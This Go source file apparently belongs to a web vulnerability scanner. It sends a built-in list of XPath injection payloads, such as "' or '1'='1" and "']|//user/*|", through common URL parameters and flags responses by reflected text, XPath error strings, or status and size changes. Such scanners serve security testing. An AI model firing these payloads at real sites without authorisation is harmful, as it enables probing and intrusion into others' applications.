package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"
)

type XPathResult struct {
	URL      string `json:"url"`
	Param    string `json:"param"`
	Payload  string `json:"payload"`
	Detected bool   `json:"detected"`
	Evidence string `json:"evidence,omitempty"`
}

var xpathParams = []string{
	"id", "page", "cat", "category", "product", "type",
	"user", "username", "name", "search", "q", "query",
	"file", "path", "section", "lang", "mode",
}

var xpathPayloads = []struct {
	payload  string
	evidence string
}{
	{"' or '1'='1", "1=1"},
	{"' or 1=1 or '", "1=1"},
	{"\" or \"1\"=\"1", "1=1"},
	{"' and '1'='2", ""},
	{"' and 1=2 and '", ""},
	{"' or 'a'='a", "a=a"},
	{"' or true() or '", "true"},
	{"' or '1'='1' and '", "1=1"},
	{"' or 1=1--", "1=1"},
	{"']|//user/*|", "user"},
	{"' and count(//user/*)>0 and '", "count"},
	{"/bookstore/book[1]", "bookstore"},
	{"/*/book[1]", "book"},
	{"//*", ""},
}

func DetectXPath(target string, timeout int) []XPathResult {
	var results []XPathResult
	client := &http.Client{
		Timeout: time.Duration(timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	baselineReq, _ := http.NewRequest("GET", target, nil)
	baselineReq.Header.Set("User-Agent", "Mozilla/5.0")
	baselineResp, err := client.Do(baselineReq)
	if err != nil {
		return results
	}
	baselineLen := baselineResp.ContentLength
	baselineStatus := baselineResp.StatusCode
	baselineResp.Body.Close()

	seen := make(map[string]bool)

	for _, param := range xpathParams {
		for _, test := range xpathPayloads {
			key := param + "|" + test.payload
			if seen[key] {
				continue
			}
			seen[key] = true

			testURL := fmt.Sprintf("%s?%s=%s", target, param, test.payload)
			req, _ := http.NewRequest("GET", testURL, nil)
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := string(body[:n])

			detected := false
			evidence := ""

			if test.evidence != "" && strings.Contains(bodyStr, test.evidence) {
				detected = true
				evidence = fmt.Sprintf("XPath expression evaluated: %s", test.evidence)
			}

			errorPatterns := []string{
				"msxsl", "saxon", "xalan", "xerces", "jdom",
				"org.xml", "javax.xml", "javax.xml.xpath",
				"TransformerException", "XPathException",
				"XPathFactory", "XPathExpressionException",
				"System.Xml.XPath", "System.Xml.XmlDocument",
				"Invalid token", "unexpected token",
				"Error loading stylesheet", "XPath parse error",
				"Unknown method", "Unknown function",
			}
			for _, p := range errorPatterns {
				if strings.Contains(bodyStr, p) {
					detected = true
					if evidence == "" {
						evidence = fmt.Sprintf("XPath error message: %s", p)
					}
					break
				}
			}

			if !detected && resp.StatusCode != baselineStatus {
				detected = true
				evidence = fmt.Sprintf("Status changed from %d to %d with XPath input", baselineStatus, resp.StatusCode)
			}

			if !detected && baselineLen > 0 && resp.ContentLength > 0 {
				diff := resp.ContentLength - baselineLen
				if diff > 100 || diff < -100 {
					detected = true
					evidence = fmt.Sprintf("Response size changed by %d bytes with XPath input", diff)
				}
			}

			if detected {
				results = append(results, XPathResult{
					URL:      target,
					Param:    param,
					Payload:  test.payload,
					Detected: true,
					Evidence: evidence,
				})
				break
			}
		}
		if len(results) > 0 {
			break
		}
	}

	return results
}
